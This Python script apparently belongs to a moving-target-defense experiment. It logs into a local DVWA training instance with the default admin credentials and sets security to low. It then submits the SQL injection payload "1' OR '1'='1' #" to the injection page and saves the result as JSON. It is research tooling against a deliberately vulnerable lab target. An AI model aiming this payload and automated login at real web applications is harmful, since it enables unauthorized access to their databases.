
import argparse
import json
import os
import time
from datetime import datetime, timezone

import requests
from bs4 import BeautifulSoup

parser = argparse.ArgumentParser()
parser.add_argument(
    "--defense",
    required=True,
    choices=["no_mtd", "time_based"],
)
parser.add_argument("--run", required=True, type=int)
args = parser.parse_args()

DEFENSE = args.defense
RUN_NUMBER = args.run

# Use the local browser-facing proxy, not the changing container IP.
BASE_URL = "http://127.0.0.1:4280"

# A benign, repeatable SQLi test against DVWA's local training page.
PAYLOAD = "1' OR '1'='1' #"

success = False
elapsed = None
error = None
http_status = None
record_count = 0
start = time.monotonic()

session = requests.Session()

try:
    # Load the login page and obtain its CSRF token.
    response = session.get(f"{BASE_URL}/login.php", timeout=10)
    response.raise_for_status()

    soup = BeautifulSoup(response.text, "html.parser")
    token = soup.find("input", {"name": "user_token"})
    user_token = token.get("value", "") if token else ""

    # Log into the local DVWA installation.
    response = session.post(
        f"{BASE_URL}/login.php",
        data={
            "username": "admin",
            "password": "password",
            "Login": "Login",
            "user_token": user_token,
        },
        timeout=10,
    )
    response.raise_for_status()

    if "logout.php" not in response.text:
        raise RuntimeError(
            "Login could not be confirmed. Check DVWA credentials and session."
        )

    # Set this session to DVWA's Low security level.
    response = session.get(f"{BASE_URL}/security.php", timeout=10)
    response.raise_for_status()
    soup = BeautifulSoup(response.text, "html.parser")
    token = soup.find("input", {"name": "user_token"})

    security_data = {
        "security": "low",
        "seclev_submit": "Submit",
    }
    if token:
        security_data["user_token"] = token.get("value", "")

    response = session.post(
        f"{BASE_URL}/security.php",
        data=security_data,
        timeout=10,
    )
    response.raise_for_status()

    # Access the SQL Injection training page.
    response = session.get(
        f"{BASE_URL}/vulnerabilities/sqli/",
        timeout=10,
    )
    response.raise_for_status()

    # Submit the same payload used for every run.
    attack_response = session.get(
        f"{BASE_URL}/vulnerabilities/sqli/",
        params={"id": PAYLOAD, "Submit": "Submit"},
        timeout=10,
    )
    http_status = attack_response.status_code
    attack_response.raise_for_status()

    elapsed = round(time.monotonic() - start, 3)
    page_text = BeautifulSoup(
        attack_response.text, "html.parser"
    ).get_text(" ", strip=True)

    # DVWA's sample users provide a simple success signal.
    expected_names = [
    ("Gordon", "Brown"),
    ("Pablo", "Picasso"),
    ("Bob", "Smith"),
    ]

    record_count = sum(
        first in page_text and last in page_text
        for first, last in expected_names
    )
    success = record_count == len(expected_names)

    print(f"Defense label: {DEFENSE}")
    print(f"Run: {RUN_NUMBER}")
    print(f"HTTP status: {http_status}")
    print(f"Expected sample names found: {record_count}/3")
    print(f"SQLi test successful: {success}")
    print(f"Elapsed time: {elapsed} seconds")

except Exception as exc:
    elapsed = round(time.monotonic() - start, 3)
    error = f"{type(exc).__name__}: {exc}"
    print(f"Experiment error: {error}")

finally:
    session.close()

result = {
    "experiment": "dvwa_sqli_scripted_preliminary",
    "attacker": "scripted",
    "defense_label": DEFENSE,
    "run": RUN_NUMBER,
    "target_url": BASE_URL,
    "success": success,
    "expected_sample_names_found": record_count,
    "http_status": http_status,
    "elapsed_seconds": elapsed,
    "error": error,
    "timestamp_utc": datetime.now(timezone.utc).isoformat(),
    "scope_note": (
        "Preliminary scripted SQLi test. The time-based controller changes "
        "the container IP; this test uses the stable local proxy URL. "
        "It does not validate database diversity or schema shuffling."
    ),
}

project_root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
results_dir = os.path.join(project_root, "results", "raw")
os.makedirs(results_dir, exist_ok=True)

filename = f"sqli_{DEFENSE}_run_{RUN_NUMBER}.json"
filepath = os.path.join(results_dir, filename)

with open(filepath, "w", encoding="utf-8") as file:
    json.dump(result, file, indent=2)

print(f"Saved result: {filepath}")
